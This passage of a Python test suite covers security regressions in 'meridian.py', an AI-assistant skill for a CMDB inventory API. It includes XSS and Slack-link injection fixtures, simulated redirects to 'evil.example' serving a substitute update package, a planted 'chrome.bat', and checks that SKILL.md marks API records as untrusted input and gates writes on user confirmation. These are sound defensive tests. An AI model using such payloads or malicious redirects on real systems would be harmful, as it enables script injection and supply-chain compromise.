    # A HOME with no ~/.meridian and blank credential env vars: if the guard ever regresses, the
    # subprocess dies "not configured" instead of querying whatever stack this machine has saved --
    # which is exactly what the first draft of this check did against the pre-fix code.
    iso = dict(os.environ, HOME=work, USERPROFILE=work, MERIDIAN_FQDN="", MERIDIAN_API_TOKEN="",
               MERIDIAN_ACTION_TOKEN="")
    victim = os.path.join(work, "victim.py")
    with open(victim, "w", encoding="utf-8") as f:
        f.write("print('original')\n")
    inp = os.path.join(work, "in.json")
    with open(inp, "w", encoding="utf-8") as f:
        json.dump({"table": "asset", "totalRecords": 0, "rows": []}, f)
    r = subprocess.run([sys.executable, MERIDIAN_PY, "report", "--html", "--input", inp,
                        "--out", victim], capture_output=True, text=True, encoding="utf-8", env=iso)
    with open(victim, encoding="utf-8") as f:
        check("report --out refuses a non-report suffix (the script survives)",
              f.read() == "print('original')\n", True)
    check("...exiting 2 with the reason", (r.returncode, "must end in" in r.stderr), (2, True))
    with open(victim, "w", encoding="utf-8") as f:   # independent of the check above
        f.write("print('original')\n")
    r = subprocess.run([sys.executable, MERIDIAN_PY, "list", "--format", "csv",
                        "--out", victim], capture_output=True, text=True, encoding="utf-8",
                       env=iso)
    with open(victim, encoding="utf-8") as f:
        check("--format csv --out refuses a non-.csv target", f.read() == "print('original')\n", True)
    check("...before any credential or API work", "must end in" in r.stderr, True)
    r = subprocess.run([sys.executable, MERIDIAN_PY, "report", "--html", "--input", inp,
                        "--out", os.path.join(work, "missing", "r.html")],
                       capture_output=True, text=True, encoding="utf-8", env=iso)
    check("report --out into a missing directory is refused", r.returncode, 2)

    # --- the token files are never an input (2026-09-25 security review) ------------------------
    cfgdir = os.path.join(work, ".meridian")
    os.makedirs(cfgdir, exist_ok=True)
    stacks = os.path.join(cfgdir, "stacks.json")
    fake = "fake-token-0000-do-not-leak"
    with open(stacks, "w", encoding="utf-8") as f:
        json.dump({"active": "s", "stacks": {"s": {"fqdn": "s.example", "token": fake}}}, f)
    out_html = os.path.join(work, "leak.html")
    r = subprocess.run([sys.executable, MERIDIAN_PY, "report", "--html", "--input", stacks,
                        "--out", out_html], capture_output=True, text=True, encoding="utf-8", env=iso)
    check("report --input refuses the saved-stacks file", (r.returncode, "never an input" in r.stderr),
          (2, True))
    check("...and writes nothing", os.path.exists(out_html), False)
    check("...nor echoes the token", fake in r.stdout + r.stderr, False)
    r = subprocess.run([sys.executable, MERIDIAN_PY, "report", "--html", "--input",
                        os.path.join(cfgdir, ".", "stacks.json"), "--out", out_html],
                       capture_output=True, text=True, encoding="utf-8", env=iso)
    check("...however the path is spelled", r.returncode, 2)
    r = subprocess.run([sys.executable, MERIDIAN_PY, "api", "-X", "POST", "CMDB/v2/data/cmdb",
                        "--body-file", stacks], capture_output=True, text=True, encoding="utf-8", env=iso)
    check("api --body-file refuses it too", (r.returncode, "never an input" in r.stderr), (2, True))
    r = subprocess.run([sys.executable, MERIDIAN_PY, "report", "--html", "--input", inp,
                        "--out", os.path.join(work, "ok.html")],
                       capture_output=True, text=True, encoding="utf-8", env=iso)
    check("an ordinary input still renders", r.returncode, 0)
    with open(os.path.join(work, "ok.html"), encoding="utf-8") as f:
        page = f.read()
    check("...under a Content-Security-Policy that allows no script or fetch",
          "Content-Security-Policy\" content=\"default-src 'none'" in page and "<script" not in page, True)

    # --- L1: ~/.meridian is tightened to 0700 even when something else created it --------------------
    if os.name != "nt":
        tmp = tempfile.mkdtemp(dir=tmp_path)
        os.chmod(tmp, 0o755)
        monkeypatch.setattr(m, "CFG_DIR", tmp)
        monkeypatch.setattr(m, "CFG_PATH", os.path.join(tmp, "config.json"))
        monkeypatch.setattr(m, "STACKS_PATH", os.path.join(tmp, "stacks.json"))
        monkeypatch.setattr(m, "_CFG_DIR_CHECKED", False)
        m.save_stacks({"active": None, "stacks": {}})
        check("a 0755 ~/.meridian is tightened to 0700", oct(os.stat(tmp).st_mode & 0o777), "0o700")

        # prune_snapshots' fixed-name temp file must not follow a planted symlink.
        tmp = tempfile.mkdtemp(dir=tmp_path)
        hist = os.path.join(tmp, "snapshots.jsonl")
        with open(hist, "w", encoding="utf-8") as f:
            for i in range(3):
                f.write(json.dumps({"schema": m.SNAPSHOT_SCHEMA, "n": i}) + "\n")
        victim = os.path.join(tmp, "victim.txt")
        with open(victim, "w", encoding="utf-8") as f:
            f.write("untouched")
        os.symlink(victim, hist + ".tmp")
        m.prune_snapshots(keep=1, path=hist)
        with open(victim, encoding="utf-8") as f:
            check("prune's temp file does not write through a planted symlink", f.read(), "untouched")
    else:
        print("  SKIP  POSIX permission checks (Windows)")

    # --- L7: alert delivery ------------------------------------------------------------------------
    try:
        m._post_webhook("http://hooks.example/slack", {"text": "x"})
        check("a plain-http webhook URL is refused", "sent", "refused")
    except ValueError:
        check("a plain-http webhook URL is refused", "refused", "refused")
    except Exception as e:   # the pre-fix code tries to connect instead
        check("a plain-http webhook URL is refused", type(e).__name__, "ValueError")

    class FakeSMTP:
        log = []
        def __init__(self, host, port, timeout=None): pass
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def starttls(self, context=None): FakeSMTP.log.append("starttls")
        def login(self, user, password): FakeSMTP.log.append("login")
        def send_message(self, msg): FakeSMTP.log.append("sent")

    monkeypatch.setattr(m, "_SMTP_CLIENT", FakeSMTP)
    try:
        m._send_email({"host": "smtp.example", "port": 25, "from": "a@example.com",
                       "to": ["b@example.com"], "user": "u", "password": "p", "starttls": False},
                      "s", "t", "<p>h</p>")
    except ValueError:
        pass
    check("SMTP login without TLS is refused, before connecting", FakeSMTP.log, [])

    v = {"firing": [{"rule": "<!channel> ping", "message": "see <https://evil.example|your bank>"}],
         "clear": [], "unevaluable": [], "stack": "demo",
         "summary": {"firing": 1, "unevaluable": 0, "clear": 0}}
    try:
        text = m.render_alerts_slack(v)["text"]
        check("Slack control sequences from rule text are escaped",
              ("<!channel>" in text, "<https://evil" in text, "&lt;!channel&gt;" in text),
              (False, False, True))
    except Exception as e:
        check("Slack renderer handles the fixture", type(e).__name__, None)


def test_selfupdate_held_dir(m, monkeypatch, tmp_path):
    """An install directory some process is sitting in must still update.

    Windows refuses to rename a directory that is any process's working directory, and the likeliest
    such process is the assistant's own shell after `cd <skill dir>`. Found verifying v2.24.2 against
    the live feed: a stamped-back install with a process parked in it failed every apply with
    WinError 32, silently, while every earlier end-to-end check had run from outside the directory.
    The simulated lock runs everywhere; the real one runs wherever the OS enforces it (Windows CI).
    """

    def fake(version):
        def _f(repo):
            return {"version": version, "tag": "v" + version,
                    "assetName": "meridiancs.v%s.skill.zip" % version,
                    "assetUrl": "https://github.com/o/r/releases/download/v%s/x.skill.zip" % version,
                    "sigUrl": "https://github.com/o/r/releases/download/v%s/x.skill.zip.sig" % version,
                    "assetSize": 1234}
        return _f

    def leftovers(install):
        return sorted(d for d in os.listdir(os.path.dirname(install))
                      if d.startswith((m.UPDATE_STAGING_PREFIX, m.UPDATE_HELD_PREFIX, "meridiancs.previous")))

    def read(install, rel):
        with open(os.path.join(install, rel), encoding="utf-8") as f:
            return f.read()

    real_replace = os.replace

    def locked_rename(src, dst):
        if os.path.realpath(src) == m.INSTALL_REAL:
            raise PermissionError(13, "simulated WinError 32: directory in use", src)
        return real_replace(src, dst)

    def scenario(mp, version, pkg_version=None):
        tmp = tempfile.mkdtemp(dir=tmp_path)
        install = _su_install(tmp, version)
        with open(os.path.join(install, "old-only.txt"), "w", encoding="utf-8") as f:
            f.write("from the old install")
        _su_env(mp, m, install, tmp)
        pkg = _su_package(tmp, pkg_version or "2.24.3")
        # raising=False so this can run against a build without the hooks -- which is how it was
        # shown to fail against the pre-fix apply path rather than only to pass against the fix.
        mp.setattr(m, "latest_release", fake(pkg_version or "2.24.3"), raising=False)
        mp.setattr(m, "_download_asset", _su_fetch(pkg), raising=False)
        return install

    monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")

    # --- 1. the directory cannot be renamed: the contents are swapped instead ----------------
    with monkeypatch.context() as mp:
        install = scenario(mp, "2.24.2")
        mp.setattr(m, "_rename_dir", locked_rename, raising=False)
        ident = os.stat(install)
        res = m.apply_update(m.check_update(force=True))
        check("a locked install directory still updates", (res.get("applied"), res.get("toVersion")),
              (True, "2.24.3"))
        check("... by swapping its contents", res.get("swap"), "contents")
        check("... in place (same directory, not a replacement)",
              os.path.samestat(ident, os.stat(install)), True)
        check("the new stamp and SKILL.md landed",
              (m.installed_version().get("version"), "stub skill 2.24.3" in read(install, "SKILL.md")),
              ("2.24.3", True))
        check("the old install's files are gone, as with a directory swap",
              os.path.exists(os.path.join(install, "old-only.txt")), False)
        check("nothing is left beside the install", leftovers(install), [])

    # --- 2. a failure mid-swap puts every old entry back -------------------------------------
    with monkeypatch.context() as mp:
        install = scenario(mp, "2.24.2")
        mp.setattr(m, "_rename_dir", locked_rename, raising=False)

        def failing_move(src, dst):
            # Only the move IN from staging fails; moving the old entry back must still work.
            if (os.path.basename(dst) == "scripts" and os.path.dirname(dst) == m.INSTALL_REAL
                    and "unpacked" in src):
                raise PermissionError(13, "simulated: cannot move scripts in", dst)
            return real_replace(src, dst)
        mp.setattr(m, "_move_entry", failing_move, raising=False)
        try:
            m.apply_update(m.check_update(force=True))
            check("a failed contents swap is reported", "applied", "raised")
        except OSError:
            check("a failed contents swap is reported", "raised", "raised")
        check("... and the old install is back, whole",
              (m.installed_version().get("version"), read(install, "SKILL.md"),
               read(install, "scripts/meridian.py"), read(install, "old-only.txt")),
              ("2.24.2", "# installed 2.24.2\n", "print('old')\n", "from the old install"))
        check("... with nothing left beside it", leftovers(install), [])

    # --- 3. a restore that cannot finish never deletes the only copy -------------------------
    with monkeypatch.context() as mp:
        install = scenario(mp, "2.24.2")
        mp.setattr(m, "_rename_dir", locked_rename, raising=False)

        def stuck_move(src, dst):
            parent = os.path.dirname(dst)
            if os.path.basename(dst) == "scripts" and parent == m.INSTALL_REAL and "unpacked" in src:
                raise PermissionError(13, "simulated: cannot move scripts in", dst)
            if os.path.basename(src) == "SKILL.md" and m.UPDATE_HELD_PREFIX in os.path.basename(os.path.dirname(src)):
                raise PermissionError(13, "simulated: cannot restore SKILL.md", src)
            return real_replace(src, dst)
        mp.setattr(m, "_move_entry", stuck_move, raising=False)
        try:
            m.apply_update(m.check_update(force=True))
            check("an incomplete restore is reported", "applied", "raised")
        except RuntimeError as e:
            check("an incomplete restore is reported, naming where the old files are",
                  m.UPDATE_HELD_PREFIX in str(e) and "SKILL.md" in str(e), True)
        kept = [d for d in leftovers(install) if d.startswith(m.UPDATE_HELD_PREFIX)]
        check("... and that directory is kept, holding the stuck file",
              len(kept) == 1 and os.path.exists(os.path.join(os.path.dirname(install), kept[0],
                                                             "SKILL.md")) if kept else False, True)

    # --- 4. for real: another process's working directory is the install ---------------------
    with monkeypatch.context() as mp:
        install = scenario(mp, "2.24.2")
        holder = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(60)"], cwd=install)
        try:
            res = m.apply_update(m.check_update(force=True))
            check("an install another process is parked in updates", res.get("applied"), True)
            # Where the OS enforces the lock this has to take the fallback; elsewhere the plain
            # rename works and must still be what runs.
            check("... via the swap this OS needs", res.get("swap"),
                  "contents" if os.name == "nt" else "directory")
            check("... and lands the new version", m.installed_version().get("version"), "2.24.3")
        finally:
            holder.kill()
            holder.wait()


WN_CHANGELOG = """Intro prose that is not an entry.

## 2.25.0 - 2026-09-23

- **Newest.** first item
  with a continuation line
- second
- third
- fourth
- fifth

## 2.24.3

- **Middle.** item

## 2.24.2

- **Oldest.** item
"""


def test_whats_new(m, monkeypatch, tmp_path):
    """The release an install moved to announces itself once, from its own CHANGELOG.md.

    Users never open the skill folder, so the changelog only reaches anyone if the skill says it.
    The detection has to survive being updated BY an older updater, which rewrites `.updatecheck`
    with the new version straight after an apply -- which is why `.lastseen` is its own file.
    """
    root = os.path.dirname(HERE)

    # --- the shipped CHANGELOG.md is well-formed ---------------------------------------------------
    with open(os.path.join(root, "CHANGELOG.md"), encoding="utf-8-sig") as f:
        real = m.parse_changelog(f.read())
    versions = [m.parse_version(v) for v, _ in real]
    check("CHANGELOG.md parses into version entries", len(real) >= 4 and all(versions), True)
    check("... newest first, no duplicates", versions == sorted(set(versions), reverse=True), True)
    check("... every entry says something", all(items for _, items in real), True)

    # What an updating install is SHOWN, not what the file holds. parse_changelog() returns items
    # already cut to WHATS_NEW_ITEM_CHARS, so their lengths can never exceed it. Measuring those is
    # how v2.33.0 shipped a fourth item that installs saw end mid-sentence while the release notes
    # said all four were whole. The newest entries are the ones announced, so they are held to it.
    shown = m.whats_new(real[m.WHATS_NEW_MAX_VERSIONS][0], real[0][0], path=os.path.join(root, "CHANGELOG.md"))
    check("the newest entries are announced whole: no item is cut mid-sentence",
          [(r["version"], i[-40:]) for r in shown for i in r["items"] if i.endswith("…")], [])
    check("... and none is hidden behind 'N more'", [r["version"] for r in shown if r.get("moreItems")], [])
    check("... across every entry one update can announce", len(shown), m.WHATS_NEW_MAX_VERSIONS)

    # --- parsing and range selection ---------------------------------------------------------------
    parsed = m.parse_changelog(WN_CHANGELOG)
    check("entries and items parse, prose ignored", [(v, len(i)) for v, i in parsed],
          [("2.25.0", 5), ("2.24.3", 1), ("2.24.2", 1)])
    check("continuation lines fold into their item", parsed[0][1][0],
          "**Newest.** first item with a continuation line")
    tmp = tempfile.mkdtemp(dir=tmp_path)
    cl = os.path.join(tmp, "CHANGELOG.md")
    with open(cl, "w", encoding="utf-8") as f:
        f.write(WN_CHANGELOG)
    wn = m.whats_new("2.24.2", "2.25.0", path=cl)
    check("everything newer than the last-seen version, newest first",
          [r["version"] for r in wn], ["2.25.0", "2.24.3"])
    check("... items capped, with the remainder counted", (len(wn[0]["items"]), wn[0].get("moreItems")),
          (m.WHATS_NEW_MAX_ITEMS, 5 - m.WHATS_NEW_MAX_ITEMS))
    check("an unknown earlier version announces only the current entry",
          [r["version"] for r in m.whats_new(None, "2.25.0", path=cl)], ["2.25.0"])
    check("a version with no entry announces nothing, not 'nothing changed'",
          m.whats_new("2.25.0", "2.26.0", path=cl), [])
    check("no changelog is no announcement, not an error", m.whats_new("2.24.2", "2.25.0",
                                                                       path=cl + ".missing"), [])

    # --- the first-session announcement ------------------------------------------------------------
    tmp = tempfile.mkdtemp(dir=tmp_path)
    install = _su_install(tmp, "2.25.0")
    with open(os.path.join(install, "CHANGELOG.md"), "w", encoding="utf-8") as f:
        f.write(WN_CHANGELOG)
    _su_env(monkeypatch, m, install, tmp)
    os.makedirs(m.CFG_DIR, exist_ok=True)
    lastseen = os.path.join(m.CFG_DIR, ".lastseen")

    def seen(v):
        with open(lastseen, "w", encoding="utf-8") as f:
            json.dump({"schema": 1, "version": v}, f)

    def announce(prior=None, local="2.25.0", state="current"):
        return m.announce_whats_new({"installedVersion": local, "state": state}, prior)

    r = announce()
    check("a fresh install announces nothing", "whatsNew" in r, False)
    check("... but records the version it started on",
          json.load(open(lastseen, encoding="utf-8")).get("version"), "2.25.0")
    check("the next session on the same version announces nothing", "whatsNew" in announce(), False)

    seen("2.24.3")
    r = announce()
    check("the first session after an update announces the new entries",
          ([x["version"] for x in r.get("whatsNew", [])], r.get("updatedFrom")), (["2.25.0"], "2.24.3"))
    check("... once: the session after says nothing", "whatsNew" in announce(), False)

    os.remove(lastseen)
    r = announce(prior={"installedVersion": "2.25.0", "state": "current"})
    check("updated by a pre-2.25 updater (cache already says the new version): current entry only",
          ([x["version"] for x in r.get("whatsNew", [])], r.get("updatedFrom")), (["2.25.0"], None))

    os.remove(lastseen)
    r = announce(prior={"installedVersion": "2.24.2", "state": "current"})
    check("replaced by hand (cache still says the old version): the whole range",
          [x["version"] for x in r.get("whatsNew", [])], ["2.25.0", "2.24.3"])

    os.remove(lastseen)
    r = announce(local=None, state="dev", prior={"installedVersion": "2.24.2"})
    check("a working tree never announces", "whatsNew" in r, False)
    check("... and never records a version", os.path.exists(lastseen), False)

    # --- the apply path announces straight away, and records it -------------------------------
    seen("2.25.0")
    pkg = _su_package(tmp, "2.26.0", extra={"meridiancs/CHANGELOG.md":
                                            "## 2.26.0\n\n- **Brand new.** thing\n\n" + WN_CHANGELOG})
    monkeypatch.setattr(m, "latest_release",
                        lambda repo: {"version": "2.26.0", "tag": "v2.26.0",
                                      "assetName": "x.skill.zip", "assetSize": 1,
                                      "assetUrl": "https://github.com/o/r/releases/download/v2.26.0/x.skill.zip",
                                      "sigUrl": "https://github.com/o/r/releases/download/v2.26.0/x.skill.zip.sig"})
    monkeypatch.setattr(m, "_download_asset", _su_fetch(pkg))
    monkeypatch.setenv("MERIDIAN_UPDATE_REPO", "jwood25/meridiancs-public")
    with open(os.path.join(install, "VERSION.json"), "w", encoding="utf-8") as f:
        json.dump({"schema": 1, "version": "2.25.0", "commit": "c"}, f)
    res = m.apply_update(m.check_update(force=True))
    check("an apply reports the new version's notes from the NEW changelog",
          [x["version"] for x in res.get("whatsNew", [])], ["2.26.0"])
    check("... and records them as seen, so the next session doesn't repeat them",
          "whatsNew" in announce(local="2.26.0", prior=m._read_updatecheck()), False)

    # --- SKILL.md carries the rules, not just the code ---------------------------------------------
    skill = skill_with("launch.md")
    for rule in ('`whatsNew` on a check result is one of two exceptions to "say nothing".',
                 "Show it **once**",
                 'never "nothing new"',
                 "read `CHANGELOG.md` in the skill folder",
                 "never reconstruct release history from memory"):
        check("SKILL.md still says: %s" % rule[:48], rule in skill, True)


_FAKE_GH = """#!%s
import json, os, shutil, sys
store, args = os.environ["FAKE_GH_STORE"], sys.argv[1:]
with open(os.path.join(store, "calls.jsonl"), "a") as f:
    f.write(json.dumps(args) + "\\n")
if args[:2] == ["release", "create"]:
    for a in args:
        if a.endswith((".skill.zip", ".skill.zip.sig")) and os.path.isfile(a):
            shutil.copy(a, store)
elif args[:2] == ["release", "download"]:
    dest = args[args.index("--dir") + 1]
    for n in os.listdir(store):
        if n.startswith("meridiancs.v"):
            shutil.copy(os.path.join(store, n), dest)
            if os.environ.get("FAKE_GH_CORRUPT") and n.endswith(".zip"):
                with open(os.path.join(dest, n), "ab") as f:
                    f.write(b"x")
"""


def test_low_findings(m, monkeypatch, tmp_path):
    """The 2026-09-22 review's low findings L4, L5, L6 and L8 -- each asserted against the old code.

    L4  the browser lookup ran whatever `chrome.bat` sat in the current directory;
    L5  outputs written from the skill folder are deleted by the next self-update, unwarned;
    L6  `api` would PUT/DELETE on the model's say-so alone, and SKILL.md's untrusted-input list
        left out the two sources most able to carry someone else's text;
    L8  the digest report interpolated non-numeric API values into HTML unescaped.
    """
    root = os.path.dirname(HERE)

    # --- L4: only absolute PATH entries, and on Windows only .exe -------------------------------
    tmp = tempfile.mkdtemp(prefix="l4-", dir=tmp_path)
    with monkeypatch.context() as mp:
        # The assistant's own shell sets this, which suppresses the Windows cwd search and hid the bug
        # on the machine it was found from. An ordinary shell does not, so the test must not either.
        mp.delenv("NoDefaultCurrentDirectoryInExePath", raising=False)
        exe = ".exe" if os.name == "nt" else ""
        planted, trusted = os.path.join(tmp, "work"), os.path.join(tmp, "bin")
        os.makedirs(planted); os.makedirs(trusted)

        def touch(path):
            with open(path, "w") as f:
                f.write("#!/bin/sh\n")
            os.chmod(path, 0o755)

        for name in ("chrome.bat", "chrome.cmd", "chrome" + exe):
            touch(os.path.join(planted, name))
        mp.chdir(planted)
        # An empty entry is POSIX's spelling of "the current directory"; Windows searches it anyway.
        mp.setenv("PATH", os.pathsep.join(["", ".", trusted]))
        found = m._find_browser()
        check("a browser planted in the current directory is not picked",
              found is None or (os.path.isabs(found) and os.path.dirname(found) != planted), True)
        check("...not even via an empty or relative PATH entry", m._which_trusted("chrome"), None)
        touch(os.path.join(trusted, "chrome" + exe))
        check("a browser in an absolute PATH directory is still found",
              m._which_trusted("chrome"), os.path.join(trusted, "chrome" + exe))
        if os.name == "nt":
            os.remove(os.path.join(trusted, "chrome.exe"))
            touch(os.path.join(trusted, "chrome.bat"))
            check("...but on Windows only as an .exe", m._which_trusted("chrome"), None)

    # --- L5: an output inside the skill folder is warned about ----------------------------------
    inside = os.path.join(m.INSTALL_DIR, "Weekly-Posture.pdf")
    warn = m.out_in_skill_dir(inside)
    check("an --out inside the skill folder is warned about", bool(warn), True)
    check("...saying what will happen to it", "deletes" in (warn or ""), True)
    check("...including a relative one from the scripts/ directory",
          bool(m.out_in_skill_dir(os.path.relpath(os.path.join(m.INSTALL_DIR, "scripts", "x.csv")))), True)
    check("an --out elsewhere is not", m.out_in_skill_dir(os.path.join(tempfile.gettempdir(), "x.pdf")), None)
    # End to end: the warning is emitted before dispatch, and report then fails on its missing
    # input -- so nothing is written into the skill folder by this test.
    r = subprocess.run([sys.executable, os.path.join(root, "scripts", "meridian.py"), "report",
                        "--input", os.path.join(tempfile.gettempdir(), "no-such-input.json"),
                        "--out", inside], capture_output=True, text=True, cwd=root)
    check("the CLI prints the warning on stderr", "skill folder" in r.stderr, True)
    check("...and wrote nothing there", os.path.exists(inside), False)
    ignored = subprocess.run(["git", "check-ignore", "-q", "top.json"], cwd=root).returncode == 0
    check("a stray output JSON at the root is gitignored", ignored, True)
    check("...but the tracked SBOM is not",
          subprocess.run(["git", "check-ignore", "-q", "sbom.cdx.json"], cwd=root).returncode, 1)

    # --- L6: writes need --allow-write; the untrusted list names every free-text source ---------
    for method, ep in (("PUT", "CMDB/v2/connector/profile/service"), ("DELETE", "CMDB/v2/smartlabel?id=1"),
                       ("PATCH", "CMDB/v2/data/cmdb"), ("POST", "CMDB/v2/connector/test/async"),
                       ("POST", "CMDB/v2/data/cmdb/../../connector/test/async")):
        check("api -X %s %s needs --allow-write" % (method, ep), bool(m.api_write_problem(method, ep)), True)
        check("...and runs with it", m.api_write_problem(method, ep, True), None)
    for method, ep in (("GET", "CMDB/v2/connector"), ("POST", "CMDB/v2/data/cmdb"),
                       ("POST", "/CMDB/v2/data/ldg"), ("POST", "CMDB/v2/data/cmd%62"),
                       ("post", "CMDB/v2/smartlabel/search")):
        check("api -X %s %s is a read" % (method, ep), m.api_write_problem(method, ep), None)
    calls = []
    monkeypatch.setattr(m, "call", lambda method, endpoint, body=None, retries=1, **kw: calls.append(method) or {})
    class A:
        method, endpoint, body, body_file = "PUT", "CMDB/v2/connector/profile/service", None, None
    refused = False
    try:
        m.cmd_api(A())
    except SystemExit:
        refused = True
    check("cmd_api refuses the PUT before anything reaches the wire", (refused, calls), (True, []))
    A.allow_write = True
    m.cmd_api(A())
    check("...and sends it once allowed", calls, ["PUT"])
    with open(os.path.join(root, "SKILL.md"), encoding="utf-8") as f:
        skill = " ".join(f.read().split())
    untrusted = skill[skill.find("### Meridian records are untrusted input"):][:700]
    check("SKILL.md's untrusted-input list names connector messages", "connector messages" in untrusted, True)
    check("...and raw api responses", "raw `api` responses" in untrusted, True)
    check("SKILL.md tells the model when --allow-write may be added",
          "Add the flag only after the user confirms that change" in skill, True)
    check("SKILL.md keeps outputs out of the skill folder",
          "Never write an output" in skill and "inside the skill folder" in skill, True)

    # --- L8: the digest escapes what it did not compute -----------------------------------------
    evil = "<img src=x onerror=alert(1)>"
    data = {"headline": {"assets": evil, "users": 5},
            "connectors": {"summary": {"connectorsEnabled": 1, "failing": evil},
                           "failures": [{"service": "S", "serviceCount": evil, "message": "m"}]},
            "breakdown": {"by": "A&B", "complete": False, "unaccountedRecords": evil,
                          "groups": [{"value": "x", "count": 1}]}}
    _, cards, body = m._digest_html(data)
    html = cards + body
    check("a string value from the API is escaped in the digest", "<img" in html, False)
    check("...rendered as text rather than dropped", "&lt;img" in html, True)
    check("...and the breakdown label is escaped exactly once",
          ("A&amp;B" in html, "&amp;amp;" in html, "&amp;lt;" in html), (True, False, False))


def test_update_redirects(m, monkeypatch, tmp_path):
    """Review finding L2: every redirect on the self-update path is held to the https-github rule.

    Driven through urllib's real redirect machinery, with a fake HTTPS handler serving canned
    responses -- so what is tested is the chain _gh_get and _download_asset actually run, not a
    handler called by hand. Nothing here touches the network.
    """
    import email.message, io, urllib.request, urllib.response

    routes = {}

    class FakeHTTPS(urllib.request.HTTPSHandler):
        # _update_open passes its own HTTPSHandler (carrying verifying_context()); run ahead of it,
        # since two handlers of one order are tried in the order they were added.
        handler_order = 400

        def https_open(self, req):
            code, location, body = routes.get(req.full_url, (404, None, b"not found"))
            hdrs = email.message.Message()
            if location:
                hdrs["Location"] = location
            resp = urllib.response.addinfourl(io.BytesIO(body), hdrs, req.full_url, code)
            resp.msg = "fake"
            return resp

    class FakeHTTP(urllib.request.HTTPHandler):
        def http_open(self, req):          # a downgrade that got past the check would land here
            resp = urllib.response.addinfourl(io.BytesIO(b"PLAINTEXT"), email.message.Message(),
                                              req.full_url, 200)
            resp.msg = "fake"
            return resp

    real_build = urllib.request.build_opener
    monkeypatch.setattr(urllib.request, "build_opener", lambda *h: real_build(*(h + (FakeHTTPS, FakeHTTP))))
    # A regression back to plain urlopen() would use urllib's cached global opener, which the patch
    # above never reaches -- so clear it too, and a regressed fetch fails here instead of going to the
    # network. Restored in the finally.
    monkeypatch.setattr(urllib.request, "_opener", None)
    tmp = tempfile.mkdtemp(prefix="l2-", dir=tmp_path)
    start = "https://github.com/o/r/releases/download/v1/p.skill.zip"
    store = "https://release-assets.githubusercontent.com/p.skill.zip"

    def attempt(fn):
        try:
            return fn(), None
        except Exception as e:  # noqa
            return None, str(e)

    routes.clear()
    routes.update({start: (302, store, b""), store: (200, None, b"PKG")})
    dest = os.path.join(tmp, "ok.zip")
    got, err = attempt(lambda: m._download_asset(start, dest))
    check("a redirect to a github storage host is followed", (got, err), (3, None))

    dest = os.path.join(tmp, "evil.zip")
    routes[start] = (302, "https://evil.example/p.skill.zip", b"")
    routes["https://evil.example/p.skill.zip"] = (200, None, b"EVIL")
    got, err = attempt(lambda: m._download_asset(start, dest))
    check("a redirect to another host is refused", (got, "refusing a redirect" in (err or "")),
          (None, True))
    check("...before anything is written", os.path.exists(dest), False)

    routes[start] = (302, "http://release-assets.githubusercontent.com/p.skill.zip", b"")
    got, err = attempt(lambda: m._download_asset(start, os.path.join(tmp, "http.zip")))
    check("a downgrade to plain http is refused", (got, "refusing a redirect" in (err or "")),
          (None, True))

    # A later hop, not just the first: the check has to hold along the whole chain.
    hop = "https://objects.githubusercontent.com/hop"
    routes[start] = (302, hop, b"")
    routes[hop] = (302, "https://evil.example/p.skill.zip", b"")
    got, err = attempt(lambda: m._download_asset(start, os.path.join(tmp, "hop.zip")))
    check("...on the second hop as well as the first", got, None)

    chain = ["https://objects.githubusercontent.com/%d" % i for i in range(m.UPDATE_MAX_REDIRECTS + 2)]
    routes[start] = (302, chain[0], b"")
    for a, b in zip(chain, chain[1:]):
        routes[a] = (302, b, b"")
    got, err = attempt(lambda: m._download_asset(start, os.path.join(tmp, "long.zip")))
    check("a redirect chain past UPDATE_MAX_REDIRECTS is refused", (got is None, bool(err)), (True, True))

    api = "https://api.github.com/repos/o/r/releases/latest"
    routes[api] = (302, "https://evil.example/latest.json", b"")
    routes["https://evil.example/latest.json"] = (200, None, b'{"tag_name":"v99.0.0"}')
    got, err = attempt(lambda: m._gh_get(api))
    check("the release lookup refuses an off-github redirect too", got, None)
    routes[api] = (200, None, b'{"tag_name":"v1.0.0"}')
    check("...and still reads a direct answer", attempt(lambda: m._gh_get(api))[0], b'{"tag_name":"v1.0.0"}')


def test_community_files(m):
    """The public repository's security and contribution front door: present, pointed at the feed,
    and warning people off pasting their environment into a public issue.

    The skill's inputs and outputs are customer inventory -- names, devices, vulnerability data --
    and the natural way to report a bug is to paste what you saw. So the redaction warning is the
    load-bearing line in every one of these files, and is asserted rather than trusted. The private
    reporting link must name the UPDATE_REPO feed: that repository is the one whose releases run on
    every install, so it is where a vulnerability report has to land.
    """
    root = os.path.dirname(HERE)

    def read(rel):
        path = os.path.join(root, *rel.split("/"))
        if not os.path.exists(path):
            return None
        with open(path, encoding="utf-8") as f:
            return f.read()

    advisories = "https://github.com/%s/security/advisories/new" % m.UPDATE_REPO
    sec, contrib = read("SECURITY.md"), read("CONTRIBUTING.md")
    cfg, bug = read(".github/ISSUE_TEMPLATE/config.yml"), read(".github/ISSUE_TEMPLATE/bug_report.yml")
    feat = read(".github/ISSUE_TEMPLATE/feature_request.yml")
    check("SECURITY.md and CONTRIBUTING.md exist", (sec is not None, contrib is not None), (True, True))
    check("issue forms exist (config, bug, feature)",
          (cfg is not None, bug is not None, feat is not None), (True, True, True))
    if None in (sec, contrib, cfg, bug, feat):
        return
    check("SECURITY.md reports privately, to the update feed's repository", advisories in sec, True)
    check("... and steers away from a public issue", "public issue" in sec, True)
    check("... and asks for no tokens, hostnames or inventory", "API tokens" in sec and "hostnames" in sec, True)
    check("... and says only the latest release is supported", "latest release is supported" in sec, True)
    check("the issue chooser offers private reporting and no blank issue",
          ("blank_issues_enabled: false" in cfg, advisories in cfg), (True, True))
    check("the bug form warns against pasting a token, hostname or inventory",
          all(w in bug for w in ("API token", "hostname", "inventory")), True)
    check("... and links private reporting", advisories in bug, True)
    check("the feature form warns too", "no tokens" in feat, True)
    check("CONTRIBUTING.md carries the redaction warning",
          all(w in contrib for w in ("API token", "hostname", "inventory")), True)
    check("... and says a pull request is reapplied internally, not merged",
          ("reapplied internally" in contrib, "not merged here" in contrib), (True, True))
    check("... and states the inbound licence", "Apache License 2.0" in contrib, True)


def test_documented_commands(m):
    """Every `meridian.py <verb> ...` the docs show parses with the real parser.

    A documented flag that does not exist costs the model an argparse error and a retry, and the
    docs are what it copies: trend-verbs.md showed `alerts rm --name kev-ceiling` for a verb that
    takes the name positionally, and recipes.md said `summary` takes `--select`. Only errors that mean
    the text is wrong fail here (unknown flags, bad choices). "Required argument missing" does not:
    prose mentions a verb by name ("run `meridian.py report`") without meaning a whole command.
    """
